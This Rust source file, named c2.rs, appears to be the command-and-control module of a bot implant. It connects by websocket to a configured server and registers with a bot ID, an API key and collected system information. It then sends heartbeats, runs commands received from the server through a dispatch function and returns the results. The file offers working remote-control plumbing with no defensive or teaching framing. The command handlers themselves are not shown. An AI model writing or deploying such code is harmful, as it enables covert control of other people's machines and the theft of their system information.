// src/c2.rs
use crate::commands;
use crate::config::Config;
use futures_util::{SinkExt, StreamExt};
use serde_json::json;
use tokio_tungstenite::{connect_async, tungstenite::Message};
use std::time::Duration;

pub async fn connect(cfg: &Config) -> Result<(), Box<dyn std::error::Error>> {
    let (ws_stream, _) = connect_async(&cfg.ws_url).await?;
    let (mut write, mut read) = ws_stream.split();

    let reg = json!({
        "type": "register",
        "bot_id": cfg.bot_id,
        "api_key": cfg.api_key,
        "info": commands::sysinfo(),
    });
    write.send(Message::Text(reg.to_string())).await?;

    let mut hb = tokio::time::interval(Duration::from_secs(cfg.heartbeat_sec));
    hb.tick().await;

    loop {
        tokio::select! {
            _ = hb.tick() => {
                let ping = json!({"type": "heartbeat"});
                let _ = write.send(Message::Text(ping.to_string())).await;
            }
            msg = read.next() => {
                match msg {
                    Some(Ok(Message::Text(text))) => {
                        if let Ok(cmd) = serde_json::from_str::<serde_json::Value>(&text) {
                            let result = commands::dispatch(cmd.clone()).await;
                            let resp = json!({
                                "type": "result",
                                "id": cmd.get("id").cloned().unwrap_or(json!(null)),
                                "data": result,
                            });
                            let _ = write.send(Message::Text(resp.to_string())).await;
                        }
                    }
                    Some(Ok(Message::Ping(p))) => {
                        let _ = write.send(Message::Pong(p)).await;
                    }
                    Some(Ok(Message::Close(_))) => break,
                    Some(Err(e)) => return Err(e.into()),
                    None => break,
                    _ => {}
                }
            }
        }
    }
    Ok(())
}
